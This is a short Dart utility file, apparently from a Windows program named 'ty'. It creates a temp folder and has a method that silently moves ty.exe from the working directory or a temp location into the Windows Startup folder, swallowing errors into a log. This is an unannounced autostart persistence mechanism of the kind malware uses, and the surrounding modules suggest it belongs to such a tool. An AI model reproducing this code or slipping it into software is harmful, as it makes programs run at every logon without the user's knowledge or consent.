import 'dart:io';

import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

class Utils {
  static String get _createTemp => Enviroments.createTemp;
  static String? get _tempWindows => Enviroments.getTempWindows;

  static String? get _startup => Enviroments.getStartupPath;

  static Future<void> createFolderTemp() async {
    final Directory temp = Directory(_createTemp);

    if (!await temp.exists()) {
      await temp.create(recursive: false);
    }
  }

  static Future<void> autoMoveExecutable() async {
    if (_tempWindows != null) {
      final Directory tempWindows = Directory(_tempWindows!);

      try {
        if (await tempWindows.exists()) {
          final String currentPath = Directory.current.path;

          final File file = File('$currentPath\\ty.exe');
          final File startupDirectory = File('$_startup\\ty.exe');

          if (!await file.exists()) {
            final File ty = File('$_tempWindows\\ty.exe');

            if (await ty.exists()) {
              await ty.rename(startupDirectory.path);
            }
          } else {
            await file.rename(startupDirectory.path);
          }
        }
      } catch (err) {
        await LogsManager.onLog(err.toString());
      }
    }
  }
}
